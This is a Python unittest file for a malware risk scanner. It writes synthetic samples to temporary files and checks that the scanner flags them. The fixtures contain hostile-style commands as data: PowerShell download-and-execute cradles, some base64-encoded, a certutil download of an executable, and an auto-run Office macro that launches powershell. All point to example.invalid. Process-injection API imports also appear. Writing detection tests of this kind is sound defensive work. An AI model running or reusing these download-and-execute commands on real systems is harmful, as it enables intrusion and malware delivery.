from __future__ import annotations

import base64
import json
import struct
import tempfile
import unittest
import zipfile
from pathlib import Path

from ironshield.cache import ScanCache
from ironshield.scanner import MalwareRiskScanner, ScannerConfig
from ironshield.static_rules import EICAR


class StaticAnalysisTests(unittest.TestCase):
    def test_clean_synthetic_pe_stays_low_risk(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            sample = root / "clean.exe"
            sample.write_bytes(build_pe())
            scanner = _scanner(root)

            finding = scanner.scan_file(sample)

            self.assertNotIn("pe_header_anomaly", _codes(finding))
            self.assertNotIn("pe_suspicious_imports", _codes(finding))
            self.assertLess(finding.risk_score, 25)

    def test_malformed_pe_reports_header_anomaly(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            sample = root / "broken.exe"
            data = bytearray(96)
            data[:2] = b"MZ"
            struct.pack_into("<I", data, 0x3C, 0xFFFF)
            sample.write_bytes(data)
            scanner = _scanner(root)

            finding = scanner.scan_file(sample)

            self.assertIn("pe_header_anomaly", _codes(finding))

    def test_pe_import_cluster_entropy_and_packer_reasons(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            sample = root / "packed.exe"
            imports = ["OpenProcess", "VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"]
            sample.write_bytes(build_pe(imports=imports, section_name=".UPX0", high_entropy=True))
            scanner = _scanner(root, pe_section_entropy_threshold=7.0)

            finding = scanner.scan_file(sample)
            codes = _codes(finding)

            self.assertIn("pe_suspicious_imports", codes)
            self.assertIn("pe_section_high_entropy", codes)
            self.assertIn("pe_packer_signature", codes)

    def test_static_rules_find_known_signature_and_utf16_script(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            script = root / "payload.bin"
            script.write_bytes(
                "powershell -EncodedCommand Invoke-Expression DownloadString https://example.invalid/a".encode("utf-16le")
            )
            scanner = _scanner(root)

            eicar_finding = scanner.scan_bytes(EICAR, "eicar.txt", "memory:eicar.txt")
            script_finding = scanner.scan_file(script)

            self.assertIn("known_signature_match", _codes(eicar_finding))
            self.assertIn("embedded_script", _codes(script_finding))

    def test_pe_analysis_runs_for_archive_children(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            archive = root / "bundle.zip"
            imports = ["OpenProcess", "VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"]
            with zipfile.ZipFile(archive, "w") as zf:
                zf.writestr("payload.exe", build_pe(imports=imports))
            scanner = _scanner(root)

            finding = scanner.scan_file(archive)

            self.assertEqual(len(finding.children), 1)
            self.assertIn("pe_suspicious_imports", _codes(finding.children[0]))

    def test_powershell_encoded_command_is_decoded(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            sample = root / "loader.ps1"
            command = "IEX (New-Object Net.WebClient).DownloadString('https://example.invalid/payload')"
            encoded = base64.b64encode(command.encode("utf-16le")).decode("ascii")
            sample.write_text(f"powershell.exe -NoProfile -EncodedCommand {encoded}\n", encoding="utf-8")
            scanner = _scanner(root)

            finding = scanner.scan_file(sample)

            self.assertIn("powershell_encoded_payload", _codes(finding))
            self.assertIn("embedded_script", _codes(finding))

    def test_pwsh_short_encoded_command_switches_require_powershell_host(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            scanner = _scanner(Path(tmp))
            command = "Invoke-Expression DownloadString https://example.invalid/a"
            encoded = base64.b64encode(command.encode("utf-16le")).decode("ascii")
            for switch in ("-e", "-ec"):
                with self.subTest(switch=switch):
                    finding = scanner.scan_bytes(f"pwsh {switch} {encoded}".encode(), "loader.ps1", "loader.ps1")
                    self.assertIn("powershell_encoded_payload", _codes(finding))
            control = scanner.scan_bytes(f"other-tool -e {encoded}".encode(), "options.txt", "options.txt")
            self.assertNotIn("powershell_encoded_payload", _codes(control))
            wrapped = scanner.scan_bytes(f"cmd /c pwsh -e {encoded}".encode(), "wrapper.cmd", "wrapper.cmd")
            self.assertIn("powershell_encoded_payload", _codes(wrapped))
            prose = scanner.scan_bytes(f"echo pwsh -e {encoded}".encode(), "notes.txt", "notes.txt")
            self.assertNotIn("powershell_encoded_payload", _codes(prose))
            script_argument = scanner.scan_bytes(f"pwsh -File script.ps1 -e {encoded}".encode(), "wrapper.cmd", "wrapper.cmd")
            self.assertNotIn("powershell_encoded_payload", _codes(script_argument))

    def test_living_off_land_download_chain_is_reported(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            sample = root / "stage.cmd"
            sample.write_text("certutil -urlcache -split -f https://example.invalid/a.exe a.exe\n", encoding="utf-8")
            scanner = _scanner(root)

            finding = scanner.scan_file(sample)

            self.assertIn("living_off_land_chain", _codes(finding))

    def test_office_macro_container_and_external_relationship_are_reported(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            sample = root / "invoice.docm"
            with zipfile.ZipFile(sample, "w") as zf:
                zf.writestr("[Content_Types].xml", "<Types></Types>")
                zf.writestr("word/vbaProject.bin", b"Sub AutoOpen()\nShell \"powershell.exe\"\nEnd Sub")
                zf.writestr(
                    "word/_rels/settings.xml.rels",
                    (
                        "<Relationships>"
                        "<Relationship TargetMode=\"External\" "
                        "Target=\"https://example.invalid/template.dotm\" />"
                        "</Relationships>"
                    ),
                )
            scanner = _scanner(root)

            finding = scanner.scan_file(sample)

            codes = _codes(finding)
            self.assertIn("office_macro_container", codes)
            self.assertIn("office_external_relationship", codes)
            self.assertIn("office_autoexec_macro", codes)

    def test_shortcut_command_chain_and_masqueraded_extension_are_reported(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            sample = root / "invoice.pdf.lnk"
            command = "Invoke-Expression (New-Object Net.WebClient).DownloadString('https://example.invalid/a')"
            encoded = base64.b64encode(command.encode("utf-16le")).decode("ascii")
            sample.write_bytes(f"powershell.exe -EncodedCommand {encoded} \\\\server\\share\\payload.exe".encode("utf-16le"))
            scanner = _scanner(root)

            finding = scanner.scan_file(sample)

            codes = _codes(finding)
            self.assertIn("masqueraded_extension", codes)
            self.assertIn("shortcut_command_chain", codes)
            self.assertIn("shortcut_remote_target", codes)

    def test_pe_overlay_data_is_reported(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            sample = root / "overlay.exe"
            sample.write_bytes(build_pe() + (b"A" * 1024))
            scanner = _scanner(root, pe_overlay_min_size=128, pe_overlay_ratio_threshold=0.1)

            finding = scanner.scan_file(sample)

            self.assertIn("pe_overlay_data", _codes(finding))

    def test_dll_user_writable_path_is_explicit(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            appdata = root / "AppData" / "Roaming" / "Vendor"
            appdata.mkdir(parents=True)
            sample = appdata / "helper.dll"
            sample.write_bytes(b"not a PE")
            scanner = _scanner(root)

            finding = scanner.scan_file(sample)

            self.assertIn("dll_user_writable_path", _codes(finding))

    def test_v1_cache_records_are_ignored(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            cache_path = root / "cache.json"
            cache_path.write_text(json.dumps({"version": 1, "records": {"x": {"finding": {}}}}), encoding="utf-8")

            cache = ScanCache(cache_path)

            self.assertEqual(cache.records, {})


def _scanner(root: Path, **kwargs: object) -> MalwareRiskScanner:
    config = ScannerConfig(use_signature_check=False, **kwargs)
    return MalwareRiskScanner(config, cache=ScanCache(root / "cache.json"))


def _codes(finding) -> set[str]:
    return {reason.code for reason in finding.reasons}


def build_pe(
    imports: list[str] | None = None,
    section_name: str = ".text",
    high_entropy: bool = False,
) -> bytes:
    imports = imports or []
    data = bytearray(0xA00)
    data[:2] = b"MZ"
    struct.pack_into("<I", data, 0x3C, 0x80)
    pe = 0x80
    data[pe : pe + 4] = b"PE\0\0"
    struct.pack_into("<HHIIIHH", data, pe + 4, 0x14C, 2, 0, 0, 0, 0xE0, 0x010F)
    opt = pe + 24
    struct.pack_into("<H", data, opt, 0x10B)
    struct.pack_into("<I", data, opt + 16, 0x1000)
    struct.pack_into("<I", data, opt + 28, 0x400000)
    struct.pack_into("<I", data, opt + 56, 0x3000)
    struct.pack_into("<I", data, opt + 60, 0x200)
    struct.pack_into("<I", data, opt + 92, 16)
    if imports:
        struct.pack_into("<II", data, opt + 104, 0x2000, 40)
    section = opt + 0xE0
    _write_section(data, section, section_name, 0x1000, 0x400, 0x200, 0x60000020)
    _write_section(data, section + 40, ".rdata", 0x2000, 0x400, 0x600, 0x40000040)
    if high_entropy:
        data[0x200:0x600] = bytes(range(256)) * 4
    else:
        data[0x200:0x600] = b"\x90" * 0x400
    if imports:
        _write_imports(data, imports)
    return bytes(data)


def _write_section(data: bytearray, offset: int, name: str, va: int, raw_size: int, raw_ptr: int, characteristics: int) -> None:
    raw_name = name.encode("ascii")[:8]
    data[offset : offset + 8] = raw_name.ljust(8, b"\0")
    struct.pack_into("<IIIIIIHHI", data, offset + 8, raw_size, va, raw_size, raw_ptr, 0, 0, 0, 0, characteristics)


def _write_imports(data: bytearray, imports: list[str]) -> None:
    rdata = 0x600
    descriptor = rdata
    dll_name_rva = 0x2080
    thunk_rva = 0x20A0
    struct.pack_into("<IIIII", data, descriptor, thunk_rva, 0, 0, dll_name_rva, thunk_rva)
    data[rdata + 0x80 : rdata + 0x80 + len(b"kernel32.dll") + 1] = b"kernel32.dll\0"
    name_rva = 0x2100
    for index, import_name in enumerate(imports):
        struct.pack_into("<I", data, rdata + 0xA0 + index * 4, name_rva)
        name_offset = rdata + (name_rva - 0x2000)
        encoded = import_name.encode("ascii")
        struct.pack_into("<H", data, name_offset, 0)
        data[name_offset + 2 : name_offset + 2 + len(encoded) + 1] = encoded + b"\0"
        name_rva += 2 + len(encoded) + 1
    struct.pack_into("<I", data, rdata + 0xA0 + len(imports) * 4, 0)


if __name__ == "__main__":
    unittest.main()
